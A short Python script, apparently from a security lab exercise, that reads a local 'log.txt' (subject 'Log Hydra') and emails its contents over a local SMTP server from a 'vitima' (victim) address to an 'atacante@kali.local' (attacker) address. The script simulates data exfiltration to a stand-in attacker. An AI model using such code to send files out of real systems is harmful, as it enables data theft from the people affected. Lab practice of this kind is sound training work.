import smtplib

texto = open("log.txt", "r").read()

servidor = smtplib.SMTP("localhost", 1025)
servidor.sendmail("vitima@teste.com", "atacante@kali.local", f"Subject: Log Hydra\n\n{texto}")
servidor.quit()

print("Log enviado com sucesso para o servidor SMTP!")